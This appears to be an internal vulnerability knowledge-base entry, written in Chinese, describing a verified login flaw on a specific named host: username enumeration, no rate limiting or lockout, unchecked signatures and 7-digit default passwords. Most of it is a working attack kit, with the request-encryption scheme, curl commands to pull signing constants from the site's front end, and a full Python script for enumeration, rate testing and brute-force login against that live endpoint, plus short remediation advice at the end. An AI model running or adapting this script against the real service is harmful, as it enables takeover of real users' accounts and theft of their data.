# api1.hdgpjs.cn /dy-svr/users/usernameLogin：用户名枚举 + 零风控 + 7 位弱口令撞库

> 来源：task#34 finding 1576（verdict=verified / confirmed）。
> 关联条目：**KB 1014**（sessionLogin/queryUserInfo 只信任请求头 userId、sessionId 不校验，可读他人明文口令并用 usernameLogin 接管）、**KB 1016**（mobileLogin/emailLogin 登录即注册）、**KB 1010**（从前端 bundle 提取 signKey/bundleId）。
> 本条目中 signKey / sessionId / 真实用户名 / 口令 / deviceId 一律脱敏为占位符，复用时按第 1 步现场从目标品牌 bundle 提取。

## 0. 结论速览

| 观察 | 判据 |
|---|---|
| 用户名存在性预言机 | 不存在 → `code 20101`「账号不存在，请先注册」；存在但口令错 → `code 20111`「密码错误」 |
| 零风控 | 10 并发 × 10 轮 = 100 次错误口令，4.26s 全部 20111（23.4 req/s），p50 0.41s / p95 0.55s 无阶梯上升；随后正确口令仍 10000 |
| 无验证码 / 无失败计数 / 无锁定 / 无 IP 频控 | 100 发后同账号同 IP 直接正确登录成功 |
| 请求签名不校验 | body 中 `sign` 换成 `"0"*32` 仍返回 `code 10000` |
| 配套弱口令 | deviceLogin 给新账号签发 **7 位纯数字**口令（10^7 空间），且 sessionLogin 会回吐明文（KB 1014） |

匿名即可：枚举全站用户名 → 对 7 位数字空间做在线撞库 → 拿到 10000 与 32 位 sessionId 即接管。

## 1. 前置与协议

- 后端：`https://api1.hdgpjs.cn`，前缀 `/dy-svr/users/`。
- 请求体：`base64( AES-128-CBC-ZeroPadding( JSON ) )`。
- 请求头：`Content-Type: text/plain`、`t`（13 位毫秒）、`userId`、`sessionId`、`deviceId`、`bundleId`、`encrypt: true`。
- 响应：`{"code":<int>,"msg":"<str>","data":"<AES 密文>"}`，同一 key/iv 解 data。

```
t   = str(int(time.time()*1000))
key = signKey[0:4] + bundleId[0:6] + t[-6:]          # 16B
iv  = deviceId[0:6] + signKey[-4:] + bundleId[-6:]   # 16B
sign = MD5( 按字段名升序拼接所有字段的 str(value) + signKey + t ).upper()
payload = base64( AES-CBC-ZeroPad( json.dumps(字段+sign) ) )
```

- `t` 既派生 AES key，又参与 sign（本端点不校验 sign，但 key 派生仍需要它），两处必须同值且落在服务端 ±5min 窗内。
- `password` 字段是 **MD5(明文) 的小写十六进制串**，不是明文。
- 常量取自公开前端 bundle（KB 1010）：

```bash
curl -sk --noproxy '*' -o web.zip https://<FRONT_HOST>/web.zip
# 或抓首页引用的主 bundle
curl -sk --noproxy '*' -A 'Mozilla/5.0' https://<FRONT_HOST>/ -o index.html
grep -oE 'src="[^"]+\.js"' index.html
curl -sk --noproxy '*' -o bundle.js https://<FRONT_HOST>/assets/<hash>.js
grep -oE '(hostProd|signKey|bundleId|version|channelId2)[^,}]{0,80}' bundle.js
```

常量形状（值已脱敏）：

```
hostProd   = https://api1.hdgpjs.cn
signKey    = <REDACTED_SIGNKEY>        # 16 字符，每品牌不同
bundleId   = com.vuedy.web             # 另一品牌实测为 com.publish.dyurl
version    = 1.0.0
channelId2 = <品牌标识>
```

**同一运营方多品牌共用同一后端与同一套算法，但 signKey/bundleId/version 各不相同**；跨品牌复用常量会解密失败。

## 2. 三发定标（先证通道与语义，再放量）

```http
POST /dy-svr/users/usernameLogin HTTP/1.1
Host: api1.hdgpjs.cn
Content-Type: text/plain
t: <ms>
userId: 
sessionId: 
deviceId: H5-pc-<rand>
bundleId: com.vuedy.web
encrypt: true

<base64(AES-CBC-ZeroPad({"username":"<TARGET>","password":"00000000000000000000000000000000","t":"<ms>","sign":"<MD5或32个0>"}))>
```

实测响应：

```json
{"code":20101,"msg":"账号不存在，请先注册"}     // 用户名不存在
{"code":20111,"msg":"密码错误"}                 // 用户名存在，口令错
{"code":10000,"msg":"成功","data":"<AES>"}      // 口令正确
```

10000 时解 data：

```json
{"userId":"<9位数字>","username":"<...>","sessionId":"<32位>", ...}
```

判据：
- 先打一个**必然不存在**的随机用户名（如 `ZZ99999`）做阴性基线，确认拿到 20101 而不是 20001/20100；否则说明协议或时间窗错了。
- 再打一个**已知存在**的账号，应得 20111。
- 20101 与 20111 必须在同一套请求头/同一 t 派生逻辑下稳定区分，重复 3 次以上一致才算预言机成立。

## 3. 无风控判定（核心，别只发 5 发就下结论）

对同一已存在账号连续提交错误口令（`"0"*32`）：

- 10 线程 × 10 轮 = 100 发，实测 **4.26s** 完成（**23.4 req/s**），100/100 返回 20111；
- 延迟 **p50 0.41s / p95 0.55s**，无阶梯式惩罚性延时；
- 全程无验证码字段、无「失败次数/剩余次数」回显、无 403/429；
- 紧接着提交**正确**口令 → `code 10000` + 新 sessionId，说明未被锁定，且此前 100 发没有把账号打进封禁桶。

补充判定：换出口 IP 不是必要条件——同 IP 同账号即可持续打，说明既无 IP 频控也无账号锁定。

## 4. 签名不校验（易被误判为「必须复刻前端」）

同一个已存在账号，把 body 内的 `sign` 替换为 `"0"*32`（AES 仍按公开算法正确加密），实测：

```json
{"code":10000,"msg":"成功"}
```

含义：
- 该端点**不校验 MD5 sign**，任何人只要拿到 signKey/bundleId（公开前端即可）就能离线构造请求，不需要逆向 sign 拼接顺序；
- 但 **AES key/iv 仍由 signKey + bundleId + t 派生**，服务端要能解密，所以 signKey 仍是必须的；
- 不要把「sign 校验」当成防护假设去排除此攻击面。

## 5. 7 位弱口令 → 在线撞库

- `deviceLogin` 对新 deviceId 自动建号并下发 **7 位纯数字**口令（10^7 空间），大量用户不会改；
- 该口令还会被 `sessionLogin` 明文回吐（KB 1014），因此**最优路径是先读明文再登录**；撞库是「读不到时」的放大路径；
- 撞库成本：单出口 23.4 req/s ≈ 2.0×10^6 次/天 → 平均 5 天覆盖 10^7（最坏 10 天），多出口/多进程可线性缩短。**零锁定让这条从理论变成可用**；
- 命中判据只有一个：`code 10000` + 解出 32 位 sessionId；20111 一律是「还没中」，不是失败。

## 6. 可直接复用的脚本（脱敏版）

```python
#!/usr/bin/env python3
# pip install pycryptodome requests
# 用途：usernameLogin 用户名枚举 / 无风控判定 / 签名不校验验证 / 定向弱口令
import argparse, base64, hashlib, json, random, string, sys, time
from concurrent.futures import ThreadPoolExecutor

import requests
from Crypto.Cipher import AES

HOST     = "https://api1.hdgpjs.cn"
SIGN_KEY = "<REDACTED_SIGNKEY>"   # 16 字符，从目标品牌前端 bundle 现场提取
BUNDLE   = "com.vuedy.web"        # 同后端多品牌共用，每品牌不同
VERSION  = "1.0.0"
CHANNEL2 = "<brand-channelId2>"
DEVICE   = "H5-pc-" + "".join(random.choices(string.ascii_letters + string.digits, k=8))

S = requests.Session()
S.trust_env = False               # 绕过本机 TUN/系统代理
S.verify = False

def md5low(s): return hashlib.md5(s.encode()).hexdigest()
def md5up(s):  return hashlib.md5(s.encode()).hexdigest().upper()

def zpad(b, bs=16):
    n = len(b) % bs
    return b if n == 0 else b + b"\x00" * (bs - n)

def derive(t, device_id):
    key = (SIGN_KEY[0:4] + BUNDLE[0:6] + t[-6:]).encode()
    iv  = (device_id[0:6] + SIGN_KEY[-4:] + BUNDLE[-6:]).encode()
    return key, iv

def build_sign(obj):
    raw = "".join(str(obj[k]) for k in sorted(obj)) + SIGN_KEY + str(obj["t"])
    return md5up(raw)

def call(path, body, user_id="", session_id="", sign=None, timeout=20):
    """sign=None 用真实 MD5；sign="0"*32 用于验证服务端是否校验签名"""
    t = str(int(time.time() * 1000))
    key, iv = derive(t, DEVICE)
    obj = {"timezone": "Asia/Shanghai", "version": VERSION, "channelId": "-1",
           "channelId2": CHANNEL2, "t": t}
    obj.update(body)
    obj["sign"] = sign if sign is not None else build_sign(obj)
    ct = base64.b64encode(AES.new(key, AES.MODE_CBC, iv).encrypt(zpad(
        json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode()))).decode()
    h = {"Content-Type": "text/plain", "t": t,
         "userId": user_id, "sessionId": session_id,
         "deviceId": DEVICE, "bundleId": BUNDLE, "encrypt": "true",
         "deviceType": "H5-pc", "lang": "cn",
         "User-Agent": ("Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 "
                        "(KHTML, like Gecko) Chrome/120.0 Mobile Safari/537.36")}
    r = S.post(HOST + path, data=ct.encode(), headers=h, timeout=timeout)
    out = {"http": r.status_code}
    try:
        j = r.json(); out["code"] = j.get("code"); out["msg"] = j.get("msg")
        if isinstance(j.get("data"), str):
            txt = AES.new(key, AES.MODE_CBC, iv).decrypt(
                base64.b64decode(j["data"])).rstrip(b"\x00")
            try:    out["data"] = json.loads(txt.decode("utf-8", "replace"))
            except Exception: out["data"] = txt.decode("utf-8", "replace")
    except Exception:
        out["raw"] = r.text[:300]
    return out

WRONG = "0" * 32

def login(username, password_md5):
    return call("/dy-svr/users/usernameLogin",
                {"username": username, "password": password_md5})

def verdict(r):
    return {20101: "NOT_EXIST", 20111: "EXISTS", 10000: "PASSWORD_OK"}.get(
        r.get("code"), "OTHER/%s" % r.get("code"))

def do_probe(user):
    r = login(user, WRONG)
    print("%-20s %-8s %-12s %s" % (user, r.get("code"), verdict(r), r.get("msg")))
    if r.get("code") == 10000:
        print(json.dumps(r.get("data"), ensure_ascii=False, indent=1))

def do_enum(path, delay):
    with open(path, encoding="utf-8") as f:
        names = [x.strip() for x in f if x.strip()]
    for u in names:
        do_probe(u)
        time.sleep(delay)

def do_rate(user, n=100, workers=10):
    lat = []
    def one(_):
        s = time.time(); r = login(user, WRONG); return r.get("code"), time.time() - s
    t0 = time.time()
    with ThreadPoolExecutor(max_workers=workers) as ex:
        res = list(ex.map(one, range(n)))
    dt = time.time() - t0
    codes = {}
    for c, _ in res: codes[c] = codes.get(c, 0) + 1
    lat = sorted(x for _, x in res)
    print({"n": n, "elapsed": round(dt, 2), "rps": round(n / dt, 2), "codes": codes,
           "p50": round(lat[len(lat) // 2], 2),
           "p95": round(lat[int(len(lat) * 0.95)], 2)})
    print("[!] 紧接着用正确口令登录一次，若仍 10000 => 无锁定；若 20100/403 => 已锁定")

def do_sign_zero(user):
    r = call("/dy-svr/users/usernameLogin",
             {"username": user, "password": WRONG}, sign="0" * 32)
    print("sign=0*32 ->", r.get("code"), r.get("msg"))
    print("[+] 服务端不校验签名" if r.get("code") in (10000, 20101, 20111)
          else "[-] 仍校验签名或协议有误")

def do_brute(user, path, limit):
    """定向撞库：逐条试候选口令，命中即停。仅在授权目标上使用。"""
    with open(path, encoding="utf-8") as f:
        cands = [x.strip() for x in f if x.strip()][:limit]
    for i, pwd in enumerate(cands, 1):
        r = login(user, md5low(pwd))
        if r.get("code") == 10000:
            print("[HIT] %s / %s" % (user, pwd))
            print(json.dumps(r.get("data"), ensure_ascii=False, indent=1))
            return
        if i % 100 == 0:
            print("... %d tried, last=%s/%s" % (i, r.get("code"), r.get("msg")), flush=True)

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--probe"); ap.add_argument("--enum")
    ap.add_argument("--delay", type=float, default=1.0)
    ap.add_argument("--rate"); ap.add_argument("--sign-zero")
    ap.add_argument("--brute"); ap.add_argument("--candidates")
    ap.add_argument("--max", type=int, default=2000)
    a = ap.parse_args()
    if a.probe:      do_probe(a.probe)
    if a.enum:       do_enum(a.enum, a.delay)
    if a.rate:       do_rate(a.rate)
    if a.sign_zero:  do_sign_zero(a.sign_zero)
    if a.brute:      do_brute(a.brute, a.candidates, a.max)
```

## 7. 判据 / 常见失败原因

| 检查 | 成立 | 反证 / 注意 |
|---|---|---|
| 用户名枚举 | 不存在 → 20101；存在 → 20111；同一协议下重复 ≥3 次稳定 | 全部 20001/20100 → 协议或 t 窗不对，不是「无枚举」 |
| 无速率限制 | 100 发错误口令全 20111、总耗时 ~4s、p95 无上升 | 出现 429/403/延迟阶梯/锁定文案 → 按实际限速重估 |
| 无账号锁定 | 100 发后正确口令仍 10000 | 「密码错误」突然变「账号异常」即为锁定 |
| 签名不校验 | sign="0"*32 仍 10000/20101/20111 | 返回 20001/签名错误 → 该端点确要 sign |
| 撞库成功 | code 10000 + data 里 32 位 sessionId，且能调 queryUserInfo 得 10000 | 只拿到 10000 但解密失败 → key/iv 或填充错 |
| 账号接管 | 用新 sessionId + 对应 userId 调 queryUserInfo 返回本人资料 | 返回他人资料或 20100 → 会话不可用 |

常见失败原因（按出现频率排序）：
1. `t` 不在服务端 ±5min 窗内，或 key 派生与 sign 用的不是同一个 t。
2. AES 用了 PKCS7，而服务端是 **ZeroPadding**。
3. `password` 传了明文，应为 MD5 小写 32 位十六进制。
4. 沿用其它品牌/子域的 signKey、bundleId（同后端多品牌，常量各不同）。
5. `Content-Type` 不是 `text/plain`，或缺少 `encrypt: true`。
6. 本机 TUN/全局代理把请求劫持成拦截页 → `trust_env=False` / `--noproxy '*'`。
7. 拿 20100「登录过期」当结论：该端点本不要求会话，出现 20100 说明打到了别的接口或被前置网关改写。
8. 未先做阴性基线（随机用户名）就直接判命中率 → 把 20101 误当失败或把 20111 误当成功。

## 8. 影响与修复

影响：匿名即可批量判定全站用户名；无风控使 7 位数字口令空间可在数天内被单出口覆盖；配合明文口令回吐（KB 1014）可批量接管真实账号（钱包/邀请关系/设备信息）。

修复建议：
- 登录失败统一文案与错误码（不区分「账号不存在」与「密码错误」），并对不存在账号做等时延处理；
- 增加图形/行为验证码、按账号+IP 双维度失败计数与指数退避、临时锁定；
- 服务端强制校验 sign 并加时间窗/防重放/请求 ID；
- deviceLogin 改为强随机口令、首次登录强制改密；
- 响应中移除 password 字段，口令加盐哈希存储；
- 对登录与枚举接口做行为风控与告警。

## 9. 关联条目

- **KB 1014**：同一后端 sessionLogin/queryUserInfo 只信任请求头 userId、sessionId 不校验 → 未授权读明文口令 → usernameLogin 接管（本条是它的「外部撞库/枚举」补充面）。
- **KB 1016**：mobileLogin/emailLogin 登录即注册、零验证码（同后端另一组登录入口）。
- **KB 1010**：从前端 bundle 提取 signKey/bundleId 的手法。